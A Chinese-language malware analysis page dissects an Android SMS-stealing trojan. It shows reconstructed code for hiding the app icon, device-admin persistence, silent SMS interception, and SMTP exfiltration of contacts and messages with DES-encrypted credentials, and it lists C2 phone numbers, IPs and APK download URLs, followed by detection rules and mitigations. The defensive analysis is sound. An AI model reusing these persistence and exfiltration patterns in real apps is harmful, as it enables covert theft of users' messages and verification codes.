---
title: Android短信木马技术分析案例：Manifest加固、持久化机制、短信拦截、SMTP数据窃取及C2基础设施溯源
description: 深度剖析某Android短信拦截木马的技术实现细节，涵盖Manifest加固配置、随机包名对抗、设备管理器持久化、短信广播/内容观察者双重监控、SMTP协议窃取通讯录与短信记录、DES加密邮箱凭证、C2基础设施溯源及传播链路分析。
category: program-analysis
tags:
- Android
- 短信木马
- 恶意代码分析
- Manifest加固
- 持久化
- 短信拦截
- SMTP数据窃取
- C2溯源
- 威胁情报
- 移动安全
date: '2024-01-15'
updated: '2026-11-18'
---
## 概述

本页面沉淀一起典型的 **Android短信拦截木马** 技术分析案例。该木马伪装成普通应用，通过社工短信（"看你做的好事"、"看你做的龌龊事"）诱导受害者安装，安装后请求短信、联系人、联网权限，实现**短信实时监控、通讯录窃取、短信记录窃取、防卸载持久化、SMTP协议数据外带**等核心功能。文章详细记录了Manifest加固配置、随机包名对抗、设备管理器滥用、双重短信监控机制、邮箱凭证DES加密存储、C2基础设施（IP、域名、VPS）溯源及传播链路（伪基站/钓鱼/通讯录传播）等完整攻击链细节。

## Manifest 加固与对抗分析

### installLocation 强制内部存储

```xml
android:installLocation="internalOnly"
```

**防御目的**：防止应用被安装到外部存储（SD卡），避免因外部存储挂载延迟导致以下功能失效：

| 失效特性 | 影响后果 |
|----------|----------|
| `ACTION_BOOT_COMPLETED` 广播接收 | 无法开机自启 |
| `DeviceAdminReceiver` 设备管理器 | 无法激活防卸载保护 |
| `Service` 后台服务 | 被 kill 且无法 restart |
| `AlarmManager` 闹钟服务 | 定时任务入口点丢失 |

> 关联知识：[[android-shelling-unshelling-techniques#动态加载与不落地技术对抗]] 中提到的加固厂商常用类似手段对抗动态分析环境。

### excludeFromRecents 隐藏近期任务

```xml
android:excludeFromRecents="false"
```

配合代码层面动态禁用主 Activity 组件：

```java
// 伪代码还原
ComponentName component = new ComponentName(this, MainActivity.class);
getPackageManager().setComponentEnabledSetting(
    component,
    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
    PackageManager.DONT_KILL_APP
);
```

**效果**：应用不显示在最近任务列表，且桌面图标消失，降低普通用户发现概率。

### 随机包名对抗静态特征匹配

```xml
package="tjkxyfmjhvdg.oprbrvvgeevv.uxqjjuqxympd"
```

- **特征**：多个样本代码逻辑、签名一致，仅包名随机
- **推测**：打包工具自动生成，意图绕过基于包名的黑名单/特征库
- **对抗建议**：基于代码相似度、证书指纹、行为特征的聚类检测而非单一包名匹配

## 持久化机制

### 设备管理器滥用

```xml
<receiver
    android:name="com.phone.stop.receiver.AdminReceiver"
    android:permission="android.permission.BIND_DEVICE_ADMIN">
    <meta-data
        android:name="android.app.device_admin"
        android:resource="@xml/device_admin" />
    <intent-filter>
        <action android:name="android.app.action.DEVICE_ADMIN_ENABLED" />
    </intent-filter>
</receiver>
```

**利用流程**：
1. 主 Activity 启动时请求 `ACTION_ADD_DEVICE_ADMIN` 激活
2. 激活后获得 `DEVICE_ADMIN_ENABLED` 广播确认
3. 卸载时系统强制要求取消设备管理器权限，阻断普通用户卸载路径

> 关联知识：[[backdoor-persistence-techniques#系统类持久化]] 中设备管理器滥用归类为系统级持久化手法；[[windows-scheduled-task-persistence-techniques#xml-隐藏与索引键篡改]] 类比 Windows 计划任务 XML 隐藏技术。

### 多入口点广播触发架构

```xml
<receiver android:name="com.phone.stop.receiver.BootReceiver">
    <intent-filter android:priority="2147483647">
        <action android:name="android.intent.action.BOOT_COMPLETED" />
        <action android:name="android.net.conn.CONNECTIVITY_CHANGE" />
        <action android:name="android.provider.Telephony.SMS_RECEIVED" />
        <action android:name="android.provider.Telephony.GSM_SMS_RECEIVED" />
        <action android:name="android.provider.Telephony.SMS_RECEIVED_2" />
        <action android:name="android.provider.Telephony.SMS_DELIVER" />
    </intent-filter>
</receiver>
```

**四大触发入口** 保证木马存活率：
| 触发点 | 作用 |
|--------|------|
| `BOOT_COMPLETED` | 开机自启核心服务 |
| `CONNECTIVITY_CHANGE` | 网络切换时拉起服务/上传数据 |
| `SMS_RECEIVED` 系列 | 短信到达实时拦截/上传 |
| 高优先级 `2147483647` | 抢占系统广播分发顺序 |

## 短信拦截与实时监控双重机制

### 短信广播接收器

```java
// 伪代码还原
public class SmsReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        if ("android.provider.Telephony.SMS_RECEIVED".equals(intent.getAction())) {
            // abortBroadcast() 阻止其他应用接收
            // 提取短信内容、发送方号码
            // 通过 SMTP 异步上传
        }
    }
}
```

**关键能力**：`abortBroadcast()` 终止有序广播，实现短信**静默拦截**，受害者手机无提示、无记录。

### 内容观察者监控短信数据库

```java
// 伪代码还原
ContentObserver smsObserver = new ContentObserver(new Handler()) {
    @Override
    public void onChange(boolean selfChange) {
        // 查询 content://sms/inbox
        // 对比上次游标获取新增短信
        // 实时上传
    }
};
getContentResolver().registerContentObserver(
    Uri.parse("content://sms"),
    true,
    smsObserver
);
```

**双重保障设计**：
- 广播接收器：捕获**到达瞬间**短信，支持拦截
- 内容观察者：监控**数据库变更**，补漏广播被拦截/丢失场景

### 服务自守护机制

```java
// Service onStartCommand 返回 START_STICKY
@Override
public int onStartCommand(Intent intent, int flags, int startId) {
    // 1. 动态注册短信广播接收器
    // 2. 注册内容观察者
    // 3. 启动定时器检查木马有效期
    return START_STICKY; // 被 kill 后系统自动重启
}

@Override
public void onDestroy() {
    // 发送自启广播或 startService 自己
    startService(new Intent(this, MonitorService.class));
}
```

**有效期检查逻辑**：服务定期校验本地时间戳/远程配置，**木马呈现"授权/订阅制"商业化运营特征**。

## 数据窃取与 SMTP 外带

### 窃取数据范围

| 数据类型 | Content Provider URI | 字段示例 |
|----------|---------------------|----------|
| 通讯录 | `content://com.android.contacts/data/phones` | 姓名、电话、邮箱、公司 |
| 短信记录 | `content://sms/inbox`, `content://sms/sent` | 地址、正文、日期、类型(收/发) |

### SMTP 协议异步发送

```java
// 伪代码还原
Properties props = new Properties();
props.put("mail.smtp.host", "smtp.163.com");
props.put("mail.smtp.port", "25/465/587");
props.put("mail.smtp.auth", "true");
props.put("mail.smtp.socketFactory.class", "javax.net.ssl.SSLSocketFactory");

Session session = Session.getInstance(props);
MimeMessage message = new MimeMessage(session);
message.setFrom(new InternetAddress(sender));
message.setRecipients(Message.RecipientType.TO, recipient);
message.setSubject("Victim Data - " + deviceId);
message.setContent(htmlBody, "text/html; charset=utf-8");

Transport.send(message); // 异步线程执行
```

**邮箱服务商偏好**：样本统一使用 **163邮箱**（smtp.163.com），注册成本低、发信限制相对宽松。

### 邮箱凭证 DES 加密存储

```java
// 资源文件/代码中存储
String encryptedEmail = "U2FsdGVkX1+..."; // Base64(DES(key, email))
String encryptedPass  = "U2FsdGVkX1+..."; // Base64(DES(key, password))

// 运行时解密
SecretKeySpec keySpec = new SecretKeySpec(DES_KEY.getBytes(), "DES");
Cipher cipher = Cipher.getInstance("DES/ECB/PKCS5Padding");
cipher.init(Cipher.DECRYPT_MODE, keySpec);
String email = new String(cipher.doFinal(Base64.decode(encryptedEmail)));
String pass  = new String(cipher.doFinal(Base64.decode(encryptedPass)));
```

**三种解密获取凭证路径**：
1. **静态分析**：提取 `DES_KEY` 编写解密脚本
2. **动态 Hook**：`javax.mail.Service#connect(host, port, user, password)` 打印明文
3. **沙箱取证**：查看 `/data/data/<pkg>/shared_prefs/` 或 `files/` 下配置文件

> 关联知识：[[threat-attribution-tracing-techniques#恶意样本沙箱与流量分析]] 中提到的动态分析提取 C2 凭证方法论。

## C2 基础设施溯源

### 木马控制端手机号（经验证为黑卡，未实名）

| 号码 | 归属地 | 备注 |
|------|--------|------|
| 15168430384 | - | 黑卡 |
| 13894651855 | - | 黑卡 |
| 13660414800 | - | 黑卡 |
| 13430222795 | - | 黑卡 |

### 分发下载站点

| URL / IP:端口 | 类型 | 地理位置/备注 |
|---------------|------|---------------|
| 118.193.170.149:2100 | FTP/HTTP | 香港 VPS |
| 118.193.157.132:1123 | FTP/HTTP | 香港 VPS |
| http://www.shunlilao.com/hyl/xiangni.apk | HTTP 下载 | 域名解析指向香港 |
| http://wusha66.net/erw2fs.apk | HTTP 下载 | 域名解析指向香港 |

**基础设施特征**：
- 统一使用 **香港 VPS** 托管，规避国内备案与监管
- 端口非标准（2100、1123），降低扫描发现率
- 域名注册信息疑似伪造/隐私保护

> 关联知识：[[c2-redirectors-malleable-c2-profiles#重定向器部署拓扑与域名前置]] 中 CDN/VPS 隐匿真实 C2 手法；[[threat-attribution-tracing-techniques#ip定位与归属分析]] 溯源方法论。

## 传播链路分析

### 传播向量

1. **伪基站/钓鱼短信/定向群发**：批量下发社工短信，诱导点击下载链接
2. **通讯录蠕虫传播**：感染设备读取通讯录，向好友发送相同诱导短信，**熟人信任链放大感染面**

### 社工话术特征

```
"看你做的好事" + [短链接/APK下载链接]
"看你做的龌龊事" + [短链接/APK下载链接]
```

**心理攻击面**：利用好奇心、恐惧心理，绕过安全意识。

> 关联知识：[[social-engineering-attack-techniques#钓鱼邮件话术与钓鱼页面技术特征]] 社工话术分类；[[phishing-website-creation-tutorial#社会工程学工具包自动化克隆]] 钓鱼页面制作；[[sim-swap-attack-case-study-alipay-bank-theft#短信劫持与验证码拦截]] 短信劫持攻击链。

## 受害规模初步统计（文章发布约两天内）

| 指标 | 数量级 |
|------|--------|
| 受害设备数 | 1,000+ |
| 窃取通讯录条数 | 数万条 |
| 窃取短信条数 | 数万条 |
| 上传邮件数 | 数百封 |

**数据外带样本截图**（文章原图）：
- 邮件主题含设备标识、时间戳
- 附件/正文为 HTML 表格：通讯录字段完整、短信含验证码/动态口令

## 检测与缓解建议

### 静态特征提取

| 维度 | 特征值 |
|------|--------|
| 权限集合 | `SEND_SMS`、`READ_SMS`、`RECEIVE_SMS`、`READ_CONTACTS`、`INTERNET`、`RECEIVE_BOOT_COMPLETED`、`BIND_DEVICE_ADMIN` |
| 组件特征 | `BootReceiver` 单接收器注册 6 个高危 Action、优先级 `2147483647` |
| 加密常量 | DES 密钥硬编码、Base64 密文资源 |
| 网络指标 | SMTP 连接 `smtp.163.com:25/465/587`、香港 VPS IP 段 |

### 行为检测规则

```yaml
# 伪代码规则示例
rule: android_sms_trojan_generic
condition:
  - request_permissions: [READ_SMS, READ_CONTACTS, BIND_DEVICE_ADMIN]
  - register_receiver: BOOT_COMPLETED + SMS_RECEIVED + CONNECTIVITY_CHANGE
  - abort_broadcast: true
  - content_observer: content://sms
  - network_connect: smtp.163.com
  - crypto_api: DES/ECB/PKCS5Padding
action: alert + quarantine
```

### 终端用户防护

1. **不点击陌生短信链接**，尤其含"好事/龌龊事"等诱导话术
2. **安装应用来源限制**：关闭"允许安装未知来源应用"
3. **权限最小化**：拒绝非通讯类应用的短信/联系人权限
4. **安全软件查杀**：支持行为启发式的移动端 EDR

### 网络层阻断

- 防火墙/网关拦截 `smtp.163.com` 非企业邮箱客户端连接
- 威胁情报平台录入上述 IP/域名，下发封禁策略

## 交叉引用与延伸阅读

| 相关主题 | 页面 | 关联点 |
|----------|------|--------|
| Android 加固与脱壳技术演进 | [[android-shelling-unshelling-techniques]] | Manifest 加固、随机包名对抗、动态加载对抗 |
| 移动应用加固厂商格局 | [[mobile-app-protection-vendor-landscape]] | 同类对抗技术在商业加固产品中的应用 |
| 威胁溯源技术体系 | [[threat-attribution-tracing-techniques]] | 样本关联、C2 基础设施聚类、攻击者画像 |
| 后门持久化技术分类 | [[backdoor-persistence-techniques]] | 设备管理器滥用、广播自启、服务守护 |
| C2 基础设施隐匿 | [[c2-redirectors-malleable-c2-profiles]] | VPS 跳板、非标端口、域名隐私保护 |
| 社会工程学攻击技术 | [[social-engineering-attack-techniques]] | 短信钓鱼话术、熟人传播链 |
| SIM Swap 与短信劫持 | [[sim-swap-attack-case-study-alipay-bank-theft]] | 短信验证码拦截的下游危害放大 |

## 总结

该案例展示了**商业化运营的 Android 短信木马**典型技术栈：
- **Manifest 层面**：`internalOnly`、`excludeFromRecents`、随机包名、高优先级广播注册
- **持久化层面**：DeviceAdmin 防卸载、多入口广播拉起、Service `START_STICKY` 自守护
- **核心功能层面**：广播拦截 + ContentObserver 双重监控、SMTP 异步外带、DES 加密凭证
- **基础设施层面**：香港 VPS 分发、163 邮箱发信、黑卡手机号联系
- **传播层面**：伪基站/钓鱼群发 + 通讯录蠕虫二次传播

**防御启示**：单一特征匹配易失效，需构建**权限组合+组件异常+行为模式+网络指标+威胁情报**多维度检测体系，并在终端侧推广权限最小化与来源限制策略。

## 来源

- [301在路上-201508-202208_275](../sources/301在路上-201508-202208_275.md)
